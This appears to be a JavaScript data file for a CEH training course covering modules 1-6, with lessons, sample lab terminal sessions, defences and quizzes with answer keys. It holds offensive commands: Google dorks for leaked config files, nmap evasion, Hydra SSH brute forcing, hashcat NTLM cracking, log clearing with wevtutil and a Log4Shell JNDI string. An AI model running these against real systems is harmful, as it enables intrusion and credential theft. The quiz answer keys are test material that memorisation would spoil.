ATLAS.section({
  id: 'cehA', code: 'LINE 2', color: 'amber', title: 'Recon to access', short: 'CEH 1-6 · Recon to access',
  blurb: 'CEH modules 1-6: the hacker mindset, gathering information, scanning, enumeration, finding weaknesses, and breaking in.',
  lessons: [
  {
    id: 'm01', title: 'Introduction to ethical hacking', tag: 'M01', level: 'Core', time: '15 min', mock: 'core',
    blocks: [
      { type: 'lead', text: 'Every attack is a simple formula: **Attack = Motive + Method + Vulnerability**. A thief (motive: money) uses a crowbar (method) on a weak back door (vulnerability). Remove any one and the attack fails. Security is mostly about removing vulnerabilities.' },
      { type: 'cards', title: 'The CIA triad + 2 (the goal of all security)', items: [
        ['🔒', 'Confidentiality', 'Only the right people can see it. Broken by: data leak, sniffing. Kept by: encryption, access control.'],
        ['✍️', 'Integrity', 'Nobody changed it secretly. Broken by: tampering. Kept by: hashes, digital signatures.'],
        ['🟢', 'Availability', 'It works when you need it. Broken by: DDoS, ransomware. Kept by: backups, redundancy.'],
        ['🪪', 'Authenticity', 'It really came from who it says. Kept by: certificates, MFA.'],
        ['🧾', 'Non-repudiation', 'You can\'t deny you did it. Kept by: digital signatures, audit logs.']
      ] },
      { type: 'cards', title: 'Who are the hackers? (the hats)', items: [
        ['🤍', 'White hat', 'Ethical hackers with permission. That\'s you.'],
        ['🖤', 'Black hat', 'Criminals: money, data theft, ransomware gangs.'],
        ['🩶', 'Grey hat', 'Hack without permission, then disclose. Still illegal.'],
        ['🧒', 'Script kiddie', 'Run others\' tools without understanding them.'],
        ['✊', 'Hacktivist', 'Political or social cause (Anonymous).'],
        ['🏛', 'State-sponsored / APT', 'Government teams, patient and well-funded (APT29, Lazarus).'],
        ['🕵', 'Insider', 'Employee or contractor misusing access. Hardest to detect.'],
        ['💥', 'Cyber terrorist', 'Aim to cause fear or physical damage.']
      ] },
      { type: 'steps', title: 'CEH hacking methodology (memorise this order)', items: [
        ['Footprinting', 'Gather info'], ['Scanning', 'Live hosts, ports'], ['Enumeration', 'Users, shares, services'], ['Vulnerability analysis', 'Find weak spots'], ['System hacking', 'Gain access, escalate, maintain, clear tracks']
      ] },
      { type: 'table', title: 'Frameworks you will hear in interviews', head: ['Framework', 'What it is', 'Used for'], rows: [
        ['Cyber Kill Chain (Lockheed Martin)', '7 steps: Recon, Weaponisation, Delivery, Exploitation, Installation, Command & Control, Actions on objectives', 'Explaining how an attack unfolds; break any link to stop it'],
        ['MITRE ATT&CK', 'A huge catalogue of real attacker tactics (why) and techniques (how), with IDs like T1566 Phishing', 'SOC detection mapping, threat hunting'],
        ['Diamond Model', 'Adversary, Infrastructure, Capability, Victim', 'Threat intelligence'],
        ['OWASP Top 10', 'Top web app risks', 'Web pentests']
      ] },
      { type: 'vs', title: 'Threat, vulnerability, risk (interview favourite)', a: { h: 'The words', items: ['**Vulnerability**: a weakness (unlocked window)', '**Threat**: something that could use it (a burglar)', '**Exploit**: the actual tool or method (climbing in)', '**Risk** = Threat × Vulnerability × Impact'] }, b: { h: 'Controls that reduce risk', items: ['**Preventive**: firewall, MFA, locks', '**Detective**: SIEM, IDS, CCTV', '**Corrective**: backups, patching, incident response', '**Deterrent**: warning banners, policy'] } },
      { type: 'table', title: 'Laws & standards (CEH asks these)', head: ['Name', 'Region / area', 'Protects'], rows: [
        ['IT Act 2000 (amended 2008)', 'India', 'Cyber crime, Sec 43 (damage), 66 (hacking), 66C (identity theft)'], ['DPDP Act 2023', 'India', 'Personal data privacy'], ['GDPR', 'EU', 'Personal data of EU residents, fines up to 4% of turnover'], ['PCI DSS', 'Card payments (global)', 'Credit card data'], ['HIPAA', 'USA healthcare', 'Patient health info'], ['SOX', 'USA', 'Financial records of public companies'], ['ISO/IEC 27001', 'Global', 'Information security management system (ISMS)']
      ] },
      { type: 'exam', items: ['Pentest types: **black box** (no info), **white box** (full info), **grey box** (some info).', 'Defense-in-depth = many layers of security, like a castle: moat, wall, guards, locked room.', 'Information assurance (IA) = CIA + authenticity + non-repudiation.'] }
    ],
    quiz: [
      { q: 'Ransomware encrypting a hospital\'s files mainly breaks which part of CIA?', o: ['Confidentiality', 'Integrity', 'Availability', 'Non-repudiation'], a: 2, why: 'Staff can\'t use the data. (Modern "double extortion" also breaks confidentiality by leaking it.)' },
      { q: 'MITRE ATT&CK is best described as…', o: ['An antivirus', 'A catalogue of real attacker tactics and techniques', 'A law', 'A firewall'], a: 1, why: 'Used by SOCs to map detections to known techniques.' },
      { q: 'A pentest where the tester gets network diagrams and source code is…', o: ['Black box', 'White box', 'Grey box', 'Red box'], a: 1, why: 'Full knowledge = white (or crystal/clear) box.' }
    ]
  },
  {
    id: 'm02', title: 'Footprinting & reconnaissance', tag: 'M02', level: 'Core', time: '18 min', mock: 'vapt',
    blocks: [
      { type: 'lead', text: 'Before a bank robbery, robbers **watch the bank for weeks**: guard shifts, camera spots, which staff smoke outside. Footprinting is that for companies, mostly from public information, without touching the target.' },
      { type: 'vs', title: 'Two styles', a: { h: 'Passive (silent)', items: ['Never touches the target directly', 'Google, LinkedIn, WHOIS, job posts, old archives', 'Target cannot detect you', 'Example: `whois example.com`'] }, b: { h: 'Active (noisy)', items: ['Interacts with the target', 'Ping, traceroute, DNS queries to their server, calling the helpdesk', 'Can be logged', 'Example: `traceroute example.com`'] } },
      { type: 'cards', title: 'What you collect', items: [
        ['🏢', 'Organisation', 'Staff names, emails, roles, office locations, partners, tech stack from job posts ("experience with Fortinet, AWS").'],
        ['🌐', 'Network', 'Domains, subdomains, IP ranges, DNS records, mail servers.'],
        ['💻', 'Systems', 'OS, web server type, software versions, open cloud buckets.']
      ] },
      { type: 'table', title: 'Google dorking (advanced search operators)', head: ['Dork', 'Finds'], rows: [
        ['`site:example.com filetype:pdf`', 'All PDFs on their site (often internal docs)'],
        ['`site:example.com inurl:admin`', 'Admin login pages'],
        ['`intitle:"index of" "backup"`', 'Open directory listings'],
        ['`site:example.com ext:sql | ext:env | ext:log`', 'Leaked database, config and log files'],
        ['`"@example.com" site:linkedin.com`', 'Employees and email format'],
        ['`cache:` / Wayback Machine', 'Old versions of pages that were later removed']
      ] },
      { type: 'note', text: 'The Google Hacking Database (**GHDB**, on exploit-db.com) has thousands of ready-made dorks.' },
      { type: 'term', title: 'Recon commands', lines: [
        ['whois example.com', 'Registrar: ...\nName Server: ns1.example.com\nCreation Date: 1995-08-14', 'Owner, registrar, name servers, dates.'],
        ['dig example.com ANY +noall +answer', 'example.com. A 93.184.215.14\nexample.com. MX 10 mail.example.com.', 'DNS records: A (IP), MX (mail), NS, TXT (SPF), CNAME.'],
        ['dig axfr @ns1.example.com example.com', '; Transfer failed.', 'Zone transfer attempt. If it works, you get EVERY host name. Misconfiguration!'],
        ['theHarvester -d example.com -b bing,crtsh', '[*] Emails found: hr@example.com ...\n[*] Hosts found: vpn.example.com', 'Emails and subdomains from public sources.'],
        ['subfinder -d example.com -silent', 'dev.example.com\nstaging.example.com', 'Passive subdomain discovery. `staging` and `dev` are often weak.']
      ] },
      { type: 'tools', items: [
        ['Maltego', 'Draws a visual graph linking people, emails, domains and IPs.', ''],
        ['Recon-ng', 'Metasploit-style framework for OSINT modules.', 'recon-ng'],
        ['Shodan', 'Search engine for internet-connected devices: webcams, servers, ICS.', 'port:3389 country:IN org:"Example"'],
        ['crt.sh', 'Certificate transparency logs reveal subdomains.', 'https://crt.sh/?q=%25.example.com'],
        ['OSINT Framework', 'A clickable tree of free OSINT tools.', ''],
        ['Sherlock', 'Find a username across hundreds of social sites.', 'sherlock johndoe'],
        ['SpiderFoot', 'Automated OSINT that runs 200+ modules.', ''],
        ['Netcraft / BuiltWith / Wappalyzer', 'What technology a website runs on.', '']
      ] },
      { type: 'story', title: 'One LinkedIn post', text: 'Many breaches start with OSINT. Attackers read job posts ("we use Citrix and Okta"), collect employee names from LinkedIn, guess the email format (`firstname.lastname@company.com`), then send targeted phishing. Nothing here needed a single "hack".' },
      { type: 'defend', items: ['Limit what job posts and staff profiles reveal about internal tech.', 'Disable DNS zone transfers to unknown servers.', 'Use WHOIS privacy; monitor for look-alike domains.', 'Run OSINT on yourself regularly (attack surface management).'] }
    ],
    quiz: [
      { q: 'Reading a company\'s job adverts is which type of footprinting?', o: ['Active', 'Passive', 'Illegal', 'Enumeration'], a: 1, why: 'You never touch their systems.' },
      { q: 'A successful DNS zone transfer (AXFR) gives you…', o: ['Admin password', 'A full list of DNS records/hostnames', 'Email contents', 'Nothing useful'], a: 1, why: 'It copies the whole zone: a map of their network.' },
      { q: 'Which tool searches for internet-connected devices?', o: ['Shodan', 'Hashcat', 'Wireshark', 'Burp'], a: 0, why: 'Shodan indexes banners from devices worldwide.' }
    ]
  },
  {
    id: 'm03', title: 'Scanning networks', tag: 'M03', level: 'Core', time: '20 min', mock: 'vapt',
    blocks: [
      { type: 'lead', text: 'Recon gave you the street. Scanning is **walking down it trying every door and window**: which houses have people (live hosts), which doors open (ports), and what is behind them (services and versions).' },
      { type: 'steps', title: 'Scanning flow', items: [
        ['Find live hosts', 'Ping sweep: `nmap -sn`'], ['Find open ports', 'SYN scan: `nmap -sS`'], ['Find services/versions', '`nmap -sV`'], ['Find OS', '`nmap -O`'], ['Go around defences', 'Fragmentation, decoys, timing'], ['Draw the network map', 'Zenmap, notes']
      ] },
      { type: 'widget', name: 'nmap' },
      { type: 'term', title: 'A real-looking Nmap session', lines: [
        ['sudo nmap -sn 192.168.56.0/24', 'Nmap scan report for 192.168.56.101\nHost is up (0.0004s latency).\nNmap done: 256 IP addresses (3 hosts up)', 'Three machines alive.'],
        ['sudo nmap -sS -sV -O -p- 192.168.56.101', 'PORT     STATE SERVICE VERSION\n21/tcp   open  ftp     vsftpd 2.3.4\n22/tcp   open  ssh     OpenSSH 4.7p1\n80/tcp   open  http    Apache 2.2.8\n445/tcp  open  netbios-ssn Samba 3.x\nOS details: Linux 2.6.9 - 2.6.33', '`-p-` = all 65,535 ports. vsftpd 2.3.4 is famous for a built-in backdoor!'],
        ['nmap --script vuln -p21 192.168.56.101', '| ftp-vsftpd-backdoor: VULNERABLE', 'NSE scripts can check for known bugs.'],
        ['nmap -T2 -f -D RND:5 192.168.56.101', '', 'Slower timing, fragmented packets, 5 random decoy IPs: evasion tricks.']
      ] },
      { type: 'widget', name: 'handshake' },
      { type: 'table', title: 'Port states Nmap shows', head: ['State', 'Means'], rows: [
        ['open', 'A service is listening and answered'], ['closed', 'Reachable, but nothing listening (got RST)'], ['filtered', 'Firewall dropped the probe, no answer'], ['open|filtered', 'Can\'t tell (common with UDP, Xmas, NULL, FIN)'], ['unfiltered', 'Reachable but state unknown (ACK scan)']
      ] },
      { type: 'tools', items: [
        ['Nmap / Zenmap', 'The king of port scanners. Zenmap is the GUI.', 'nmap -sC -sV target'],
        ['Masscan', 'Scans the whole internet\'s port 80 in minutes. Very fast, very loud.', 'masscan -p80,443 10.0.0.0/8 --rate 10000'],
        ['RustScan', 'Fast port finder that hands results to Nmap.', 'rustscan -a 10.10.10.5'],
        ['hping3', 'Craft custom packets (any flag) for testing firewalls.', 'hping3 -S -p 80 -c 3 10.10.10.5'],
        ['Angry IP Scanner', 'Simple GUI ping sweep for beginners.', ''],
        ['Netcat', 'Swiss-army knife: banner grab, connect, listen.', 'nc -nv 10.10.10.5 21']
      ] },
      { type: 'cards', title: 'Banner grabbing & OS fingerprinting', items: [
        ['🏷', 'Banner grab', 'Connect and read the welcome text: `220 (vsFTPd 2.3.4)`. Tells you software and version.'],
        ['⏳', 'TTL trick', 'Ping reply TTL near 64 = Linux, near 128 = Windows, near 255 = network device.'],
        ['🕵', 'Idle (zombie) scan', 'Uses another quiet host\'s IP ID counter so your IP never appears to the target.']
      ] },
      { type: 'defend', items: ['Close unused ports; expose only what is needed.', 'Firewall + IDS/IPS (Snort/Suricata) to detect scans.', 'Hide or change service banners.', 'Watch logs for many connection attempts from one IP.'] },
      { type: 'exam', items: ['Xmas = FIN+PSH+URG. NULL = no flags. Both: no reply = open|filtered, RST = closed; **don\'t work on Windows**.', 'ACK scan maps firewall rules; it does **not** find open ports.', '`-T0` paranoid … `-T5` insane timing.', 'TCP connect scan (`-sT`) completes the handshake, so it is logged.'] }
    ],
    quiz: [
      { q: 'Which Nmap scan is "half-open"?', o: ['-sT', '-sS', '-sU', '-sV'], a: 1, why: 'SYN scan sends RST instead of the final ACK.' },
      { q: 'Ping reply TTL = 127 most likely means…', o: ['Linux', 'Windows', 'Cisco router', 'Android'], a: 1, why: 'Windows starts at 128 and lost 1 hop.' },
      { q: 'Which scan hides your IP using a third host?', o: ['Idle/zombie scan', 'Xmas', 'UDP', 'Ping sweep'], a: 0, why: '`nmap -sI zombie target`.' }
    ]
  },
  {
    id: 'm04', title: 'Enumeration', tag: 'M04', level: 'Core', time: '18 min',
    blocks: [
      { type: 'lead', text: 'Scanning found an open door. Enumeration is **walking into the reception and reading the staff list, room numbers and notice board**. You make active connections and ask services to tell you usernames, shares, groups and settings.' },
      { type: 'table', title: 'What to enumerate on which port', head: ['Service', 'Port', 'What it leaks', 'Tool'], rows: [
        ['NetBIOS / SMB', '137-139, 445', 'Computer names, shares, users, domain', '`nbtstat -A ip`, `enum4linux`, `smbclient -L`'],
        ['SNMP', 'UDP 161', 'Users, processes, network interfaces, routes', '`snmpwalk -v2c -c public ip`, `onesixtyone`'],
        ['LDAP', '389 / 636', 'Whole Active Directory: users, groups, computers', '`ldapsearch`, JXplorer'],
        ['NTP', 'UDP 123', 'Connected hosts, time, internal IPs', '`ntpq -p`, `ntpdate`'],
        ['SMTP', '25', 'Valid email users via VRFY / EXPN / RCPT TO', '`smtp-user-enum`'],
        ['DNS', '53', 'Hostnames via zone transfer', '`dig axfr`, `dnsrecon`'],
        ['NFS', '2049', 'Shared folders mountable by anyone', '`showmount -e ip`'],
        ['SMB/RPC', '135, 445', 'User lists via null session (old Windows)', '`rpcclient -U "" ip`']
      ] },
      { type: 'term', title: 'Enumerating a lab target', lines: [
        ['enum4linux -a 192.168.56.101', 'Users: msfadmin, user, service\nShare: tmp  Mapping: OK, Listing: OK', 'Users and an open `tmp` share.'],
        ['smbclient //192.168.56.101/tmp -N', 'smb: \\> ls', '`-N` = no password. Browse the share.'],
        ['snmpwalk -v2c -c public 192.168.56.102', 'iso.3.6.1.2.1.1.5.0 = STRING: "PRINTER-HR-02"', 'Default community string "public" works = information leak.'],
        ['smtp-user-enum -M VRFY -U users.txt -t 192.168.56.101', '192.168.56.101: root exists\n192.168.56.101: admin exists', 'Valid usernames, ready for password attacks.']
      ] },
      { type: 'cards', title: 'Key ideas', items: [
        ['👤', 'Null session', 'Connecting to Windows IPC$ share with empty username/password. Old systems leaked user lists.'],
        ['🏘', 'SNMP community string', 'Like a password for SNMP. Defaults "public" (read) and "private" (write) are often left on.'],
        ['🔢', 'NetBIOS name', '16 characters: 15 for the name + 1 that says the service type (e.g. <20> file server).']
      ] },
      { type: 'defend', items: ['Disable SMBv1, null sessions, and unused services.', 'Change SNMP community strings, use SNMPv3 (encrypted + auth).', 'Disable SMTP VRFY/EXPN; restrict DNS zone transfers.', 'Block 137-139/445 at the internet edge.'] },
      { type: 'exam', items: ['SNMPv3 is the only version with encryption and authentication.', '`nbtstat -A <IP>` reads the remote NetBIOS name table.', 'Enumeration needs an **active connection**, unlike passive footprinting.'] }
    ],
    quiz: [
      { q: 'Default SNMP read-only community string is…', o: ['admin', 'public', 'private', 'root'], a: 1, why: '"public" = read, "private" = read-write.' },
      { q: 'Which SMTP command confirms a user exists?', o: ['HELO', 'VRFY', 'DATA', 'QUIT'], a: 1, why: 'VRFY (verify) and EXPN (expand list) leak users.' }
    ]
  },
  {
    id: 'm05', title: 'Vulnerability analysis', tag: 'M05', level: 'Core', time: '16 min', mock: 'vapt',
    blocks: [
      { type: 'lead', text: 'A **car service check-up**: the mechanic plugs in a scanner that lists every known fault for your model. Vulnerability scanners do this for computers: they compare what they find against databases of known weaknesses (CVEs) and rank them by danger.' },
      { type: 'cards', title: 'The vocabulary', items: [
        ['🆔', 'CVE', 'A unique ID for a public vulnerability, e.g. `CVE-2021-44228` (Log4Shell).'],
        ['📊', 'CVSS', 'A 0-10 severity score. 0.1-3.9 Low, 4-6.9 Medium, 7-8.9 High, 9-10 Critical.'],
        ['🗂', 'CWE', 'The type of mistake, e.g. CWE-89 = SQL injection.'],
        ['🇺🇸', 'NVD', 'NIST\'s database of CVEs with scores.'],
        ['🔥', 'CISA KEV', 'List of vulnerabilities attackers are exploiting right now. Patch these first.'],
        ['📈', 'EPSS', 'Probability a CVE will be exploited in the next 30 days. Helps prioritise.']
      ] },
      { type: 'steps', title: 'Vulnerability management life cycle', items: [
        ['Pre-assessment', 'Identify assets, set scope'], ['Assessment', 'Scan and verify'], ['Risk assessment', 'Prioritise by impact'], ['Remediation', 'Patch, configure, mitigate'], ['Verification', 'Rescan to confirm fixed'], ['Monitor', 'Repeat continuously']
      ] },
      { type: 'vs', title: 'Scanner types', a: { h: 'Unauthenticated / external', items: ['Sees what an outsider sees', 'Fewer findings, more false positives', 'Quick'] }, b: { h: 'Authenticated / credentialed', items: ['Logs in and checks installed software and patches', 'Far more accurate', 'Preferred for internal audits'] } },
      { type: 'tools', items: [
        ['OpenVAS / Greenbone', 'Free, open-source scanner. You have used this!', 'gvm-start'],
        ['Nessus', 'Industry favourite by Tenable. Nessus Essentials is free for 16 IPs.', ''],
        ['Qualys VMDR', 'Cloud-based, used by big companies.', ''],
        ['Nikto', 'Quick web-server checker for dangerous files and old versions.', 'nikto -h http://192.168.56.101'],
        ['Nuclei', 'Fast template-based scanner, popular in bug bounty.', 'nuclei -u https://target -severity critical,high'],
        ['Trivy', 'Scans container images and code for known CVEs.', 'trivy image nginx:1.19']
      ] },
      { type: 'story', title: 'Log4Shell, CVE-2021-44228 (CVSS 10.0)', text: 'A logging library used in millions of Java apps would run attacker code if it logged a string like `${jndi:ldap://evil/a}`. Attackers typed it into chat boxes, usernames and headers. Vulnerability scanners and asset inventories decided who could patch in hours versus weeks.' },
      { type: 'list', title: 'Writing a good finding (what a VAPT report needs)', items: ['**Title & severity** (CVSS)', '**Affected asset** (IP, URL)', '**Description** in plain English', '**Proof**: screenshot or request/response', '**Impact**: what a real attacker could do', '**Fix**: specific steps, e.g. "upgrade Apache to 2.4.62"'] },
      { type: 'exam', items: ['False positive = scanner says vulnerable but it isn\'t. False negative = misses a real one (more dangerous).', 'CVSS v3.1 and v4.0 both run 0-10; 9.0+ is Critical.'] }
    ],
    quiz: [
      { q: 'CVSS 9.8 is rated…', o: ['Medium', 'High', 'Critical', 'Low'], a: 2, why: '9.0-10.0 = Critical.' },
      { q: 'Which is more dangerous for a defender?', o: ['False positive', 'False negative', 'True negative', 'Both are harmless'], a: 1, why: 'A false negative is a real hole you don\'t know about.' },
      { q: 'An ID like CVE-2021-44228 identifies…', o: ['A malware family', 'A specific public vulnerability', 'A company', 'A firewall rule'], a: 1, why: 'CVE = Common Vulnerabilities and Exposures.' }
    ]
  },
  {
    id: 'm06', title: 'System hacking', tag: 'M06', level: 'Advanced', time: '22 min', mock: 'vapt',
    blocks: [
      { type: 'lead', text: 'Now the burglar is **inside the building**. System hacking has four goals: get in (crack a password or exploit), get more power (privilege escalation), stay in (persistence), and hide (clear tracks).' },
      { type: 'steps', title: 'The system hacking cycle', items: [
        ['Gain access', 'Password cracking, exploits'], ['Escalate privileges', 'User → admin/root'], ['Execute apps', 'Keyloggers, remote tools'], ['Hide files', 'Rootkits, steganography, ADS'], ['Cover tracks', 'Clear logs']
      ] },
      { type: 'table', title: 'Password attack types', k: 'from your slides', head: ['Type', 'How', 'Example'], rows: [
        ['Non-electronic', 'No tech needed', 'Shoulder surfing, dumpster diving, social engineering'],
        ['Active online', 'Guess directly against the live login', 'Dictionary, brute force, password spraying with Hydra'],
        ['Passive online', 'Listen, don\'t touch', 'Sniffing, man-in-the-middle, replay'],
        ['Offline', 'Steal the hash file, crack at home on your GPU', 'Hashcat, John, rainbow tables']
      ] },
      { type: 'widget', name: 'password' },
      { type: 'term', title: 'Cracking in the lab', lines: [
        ['hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.101 -t 4', '[22][ssh] host: 192.168.56.101  login: admin  password: sunshine', 'Online dictionary attack on SSH.'],
        ['john --wordlist=rockyou.txt hashes.txt', 'sunshine         (admin)', 'Offline crack with John the Ripper.'],
        ['hashcat -m 1000 ntlm.txt rockyou.txt -r rules/best64.rule', 'aad3b...:Summer2025!', '-m 1000 = NTLM (Windows). Rules turn "summer" into "Summer2025!".']
      ] },
      { type: 'cards', title: 'Privilege escalation', items: [
        ['↕️', 'Vertical', 'Normal user → admin/root. Via kernel exploits, misconfigured sudo, SUID files, weak service permissions.'],
        ['↔️', 'Horizontal', 'One user → another user at the same level (reading a colleague\'s mail).'],
        ['🔍', 'Find paths', '`linpeas.sh` / `winPEAS.exe` scan for escalation paths automatically.'],
        ['📚', 'GTFOBins / LOLBAS', 'Lists of normal Linux/Windows programs that can be abused to escalate or run code.']
      ] },
      { type: 'cards', title: 'Windows authentication attacks', items: [
        ['#️⃣', 'Pass-the-hash', 'Log in with the NTLM hash itself, no need to crack it.'],
        ['🎫', 'Kerberoasting', 'Request service tickets for accounts with SPNs, crack them offline.'],
        ['🥇', 'Golden ticket', 'Forge any Kerberos ticket after stealing the KRBTGT hash. Domain = owned.'],
        ['🧠', 'Mimikatz', 'Dumps passwords and hashes from Windows memory (LSASS).']
      ] },
      { type: 'cards', title: 'Hiding & covering tracks', items: [
        ['🕳', 'Rootkits', 'Hide inside the OS so files and processes vanish from normal tools.'],
        ['🖼', 'Steganography', 'Hide data inside images or audio (`steghide`).'],
        ['📎', 'NTFS ADS', 'Alternate Data Streams hide a file behind another: `notepad.txt:secret.exe`.'],
        ['🧽', 'Clearing logs', '`wevtutil cl Security` on Windows. Leaves Event 1102, which SOCs alert on!']
      ] },
      { type: 'defend', items: ['Long passphrases + MFA everywhere; lock out after failed attempts.', 'Use slow, salted hashes (bcrypt, Argon2). Salt defeats rainbow tables.', 'Least privilege, patching, LAPS for unique local admin passwords.', 'EDR to catch Mimikatz/LSASS access; Credential Guard.', 'Forward logs to a SIEM so deleting local logs doesn\'t erase evidence.'] },
      { type: 'exam', items: ['**Salt** = random data added before hashing so identical passwords get different hashes.', 'Rainbow table = precomputed hash lookups. Defeated by salting.', 'Password spraying = one common password against many users (avoids lockouts).', 'Hashcat modes: 0 MD5, 100 SHA1, 1000 NTLM, 1800 sha512crypt, 22000 WPA.'] }
    ],
    quiz: [
      { q: 'Trying "Winter2025!" against 500 accounts once each is…', o: ['Brute force', 'Password spraying', 'Rainbow table', 'Shoulder surfing'], a: 1, why: 'One password, many users, avoids lockout.' },
      { q: 'What defeats rainbow tables?', o: ['Longer usernames', 'Salting', 'Base64', 'Firewalls'], a: 1, why: 'A unique salt makes precomputed tables useless.' },
      { q: 'Event ID 1102 means…', o: ['User logged in', 'Audit log was cleared', 'New service', 'Password changed'], a: 1, why: 'A cleared Security log is a classic "cover tracks" alert.' }
    ]
  }
  ]
});
